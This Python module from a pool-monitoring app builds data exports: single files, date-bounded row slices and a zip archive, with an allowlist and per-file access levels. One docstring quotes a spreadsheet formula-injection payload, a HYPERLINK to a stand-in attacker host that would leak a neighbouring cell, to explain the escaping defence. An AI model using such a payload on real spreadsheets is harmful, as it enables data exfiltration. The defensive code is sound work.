"""Downloading the history: one file, a slice of rows, or everything as a zip,
with every cell made safe to open in a spreadsheet.

server.py re-exports every name here.
"""
from . import config
import csv, os


# ---------------------------------------------------------------- export
# The owner's own history, in a form they can keep.
#
# There was no route at all: the record lives on an Azure Files share mounted on
# a VM they do not log into, behind a managed identity that belongs to the VM,
# and the site is behind Entra. Their only two routes to a multi-year history of
# their own pool were `az ssh` to the server or an Azure portal sign-in. Printing —
# the de facto export — prints forty rows of nine thousand.
#
# An allowlist of names, not a path the caller supplies: this reads files from
# the data directory and a caller-chosen filename is a directory traversal
# waiting to be written. Anything not named here cannot be fetched.
# What each file COSTS to read. Priced by the DATA, not by the route.
#
# /api/export needs admin because "a view account could download every reading,
# every dose, every settings change and audit.csv itself -- the record of who
# did what". /api/rows was then added at `view`, reading the same allowlist out
# of the same directory, and a view account could page the entire audit log 500
# rows at a time. Both tables agreed with themselves, so the authz selftest
# passed; nothing asked whether two routes over the same bytes cost the same.
#
# A file absent from here costs `admin`, so a new one is shut until somebody
# prices it -- the direction access.NEEDS already chose for routes.
FILE_NEEDS = {
    "samples.csv":     "view",   # equipment state, already on the public page
    "readings.csv":    "view",
    "lab.csv":         "view",
    "leslies.csv":     "view",
    "manual.csv":      "view",
    "wg_targets.csv":  "view",
    "corrections.csv": "view",
    # Public weather for a location rounded to 0.1 degree -- the same pair
    # the Collection tab, which is `view`, prints as what is sent.
    "weather.csv":     "view",
    "chemicals.csv":   "operate",  # what was added, and who added it
    "maintenance.csv": "operate",  # what was cleaned, and who said so
    "pool_shape.json": "operate",
    # The household's water: drains and fills, as the meters counted them.
    # Private like Home, which is where it will be shown.
    "meters.csv":      "view",
    "audit.csv":       "admin",    # who changed what, including credentials
}


EXPORTABLE = {
    "samples.csv":     "AqualinkD equipment samples",
    "readings.csv":    "WaterGuru pod readings",
    "lab.csv":         "WaterGuru lab results",
    "leslies.csv":     "Leslie's lab results",
    "manual.csv":      "Readings entered by hand",
    "chemicals.csv":   "Doses logged",
    "stock.csv":       "Chemicals bought and counted",
    "corrections.csv": "Corrections applied to readings",
    "audit.csv":       "Who changed what",
    "maintenance.csv": "Filter and cell cleanings, plumbing changes and pod batteries marked",
    "wg_targets.csv":  "WaterGuru's own target ranges",
    "weather.csv":     "Daily weather at the pool, from Open-Meteo",
    "meters.csv":      "Water meters and the drain valve, as Home Assistant reported them",
    # NOT a CSV, and the only artefact in here the owner made by hand rather
    # than collected. Twenty minutes of tracing an outline over a photograph,
    # with its scale point, depth model, ledge and bench -- on the tab whose
    # whole argument is that a traced outline beats a remembered 0.85 -- and it
    # could not be got out of the product. The photograph is deliberately never
    # stored, so this JSON is the entire record of that work.
    "pool_shape.json": "The traced pool and spa outline",
}


_FORMULA_LEAD = ("=", "+", "-", "@", "\t", "\r")


def spreadsheet_safe(cell):
    """A CSV cell a spreadsheet will show rather than evaluate.

    The exports are opened in Excel, Numbers and Sheets, and every one of them
    treats a cell starting = + - @ (or a tab or CR before one) as a FORMULA.
    Several columns hold text somebody else chose -- a dose note, an identity
    header, a collector's message in runs.csv, a vendor's own field -- so
    `=HYPERLINK("https://evil.example.com/?"&A1, "open")` in a note became a
    live link carrying the neighbouring cell. The OWASP remedy: a leading
    apostrophe, which every spreadsheet reads as "this is text" and hides.

    A negative number is a formula by this rule too, and is prefixed with the
    rest: a reading of -0.2 arrives as the text '-0.2, which is the honest cost
    of a rule that cannot tell a number from an expression without evaluating it.
    """
    s = "" if cell is None else str(cell)
    return "'" + s if s.startswith(_FORMULA_LEAD) else s


def export_one(name, cfg):
    """One file, as bytes. None when the name is not exportable or not there.

    A CSV is rewritten cell by cell through spreadsheet_safe(); the JSON
    outline is not a spreadsheet and goes as it is.
    """
    if name not in EXPORTABLE:
        return None
    p = os.path.join(config.data_dir(cfg), name)
    if not os.path.exists(p):
        return None
    if not name.endswith(".csv"):
        with open(p, "rb") as f:
            return f.read()
    import io
    out = io.StringIO()
    w = csv.writer(out, lineterminator="\n")
    with open(p, newline="", encoding="utf-8", errors="replace") as f:
        for row in csv.reader(f):
            w.writerow([spreadsheet_safe(c) for c in row])
    return out.getvalue().encode("utf-8")


# How many rows one /api/rows call may return. A year of samples is ~35,000
# rows and nobody wants that in a fetch; the caller pages by narrowing the
# dates, and the response says when it truncated so the page can say so too.
ROWS_MAX = 500


def rows_slice(name, cfg, since="", until="", limit=ROWS_MAX):
    """A date-bounded slice of one CSV, newest first.

    WHY THIS EXISTS

    The data tables render at most MAX_RENDER rows and show DEFAULT_SHOW of
    them, and they say so -- "showing 40 of 387", "11,120 older rows were not
    searched". That honesty was added because silent truncation is the worse
    failure. But admitting a limit is not the same as lifting it: on this
    install the controller writes 96 rows a day, so by the time a reader wants
    last month the page cannot reach it at all and the only route to it was
    downloading the whole file.

    Allowlisted by name, like export_one, because this reads files from the
    data directory and a caller-supplied path is a directory traversal waiting
    to be written.
    """
    if name not in EXPORTABLE or not name.endswith(".csv"):
        return None
    p = os.path.join(config.data_dir(cfg), name)
    if not os.path.exists(p):
        return None
    # CORRECTIONS ARE APPLIED HERE TOO, because this slice REPLACES the table
    # that was built with them.
    #
    # This read the CSV raw while the table it overwrites comes from
    # render.rows(), which applies corrections.csv — so one click on Fetch
    # resurrected a reading the owner had explicitly dropped and reverted a
    # corrected value, in place, with no notice. Measured: render.rows("lab.csv")
    # gave ta 73 where /api/rows gave 95, and /api/rows returned the 2026-05-21
    # Leslie's row the owner had dropped.
    #
    # The comment that used to sit here said these are "the same names the
    # loaders use, so a slice cannot disagree with the table it fills". The
    # column names were the same and the READ was not. CLAUDE.md: "render.py
    # owns the loaders... Two tabs must not be able to disagree about what the
    # current alkalinity is" — and corrections exist precisely so that a fix
    # does not undo itself.
    from . import render as _render
    TS = ("ts", "measured", "at", "recorded")
    out, total = [], 0
    with open(p, newline="") as f:
        _all = list(csv.DictReader(f))
    _src = _render.CORRECTABLE.get(name)
    if _src:
        from . import corrections as _CORR
        _all = _CORR.apply(_all, _src)
    for r in _all:
        key = next((r.get(c) for c in TS if r.get(c)), "")
        if since and key < since:
            continue
        # `until` INCLUDES the day it names. These are string compares
        # against ISO timestamps, so a bare "2026-08-03" sorts before
        # "2026-08-03T00:13:00" and excluded the whole of the third -- an
        # off-by-one-day that reads as missing data rather than as a
        # boundary choice. A caller who wants an exclusive bound passes a
        # full timestamp.
        if until and key > (until + "\uffff" if len(until) <= 10 else until):
            continue
        total += 1
        out.append(r)
    out.sort(key=lambda r: next((r.get(c) for c in TS if r.get(c)), ""), reverse=True)
    return {"file": name, "rows": out[:limit], "matched": total,
            "returned": min(total, limit),
            # Say it, rather than leaving the caller to infer it from a count
            # that happens to equal the cap.
            "truncated": total > limit, "limit": limit}


def export_zip(cfg):
    """Everything, as a zip. Built in memory — the whole history is a few MB."""
    import io, zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        readme = ["poolhound export", "=" * 16, ""]
        for name, what in EXPORTABLE.items():
            blob = export_one(name, cfg)
            if blob is None:
                continue
            z.writestr(f"poolhound/{name}", blob)
            # Line counts describe a CSV. For the JSON outline they would be
            # meaningless, so it gets its size instead of a number that looks
            # like a row count and is not one.
            if name.endswith(".csv"):
                readme.append(f"{name:18} {what}  ({blob.count(chr(10).encode()[0])} lines)")
            else:
                readme.append(f"{name:18} {what}  ({len(blob):,} bytes)")
        readme += ["", "These are the files poolhound stores, with one change: a CSV cell",
                   "that starts with = + - @ (which a spreadsheet would run as a",
                   "formula) carries a leading ' so it opens as text. Corrections",
                   "in corrections.csv are applied when the page is rendered and are",
                   "NOT folded into readings.csv — the raw response is kept as the",
                   "record of what the lab actually said.",
                   "",
                   # The README asserted completeness, so an owner who exported
                   # before a rebuild believed they had everything and then had
                   # to re-enter every setting. Say what is left out and why.
                   "What is NOT here: config.toml, which holds this install's",
                   "settings and the PATHS to its credentials. It is deliberately",
                   "left out so an export can be shared without thinking about it.",
                   "Copy it yourself from the data directory if you are moving",
                   "the install rather than taking your history elsewhere.",
                   "",
                   "pool_shape.json reloads on the Pool Volume tab. The photograph",
                   "it was traced over is never stored, by design, so choose the",
                   "picture again if you want to re-trace it — the depths and the",
                   "volume work without it."]
        z.writestr("poolhound/README.txt", "\n".join(readme) + "\n")
    return buf.getvalue()
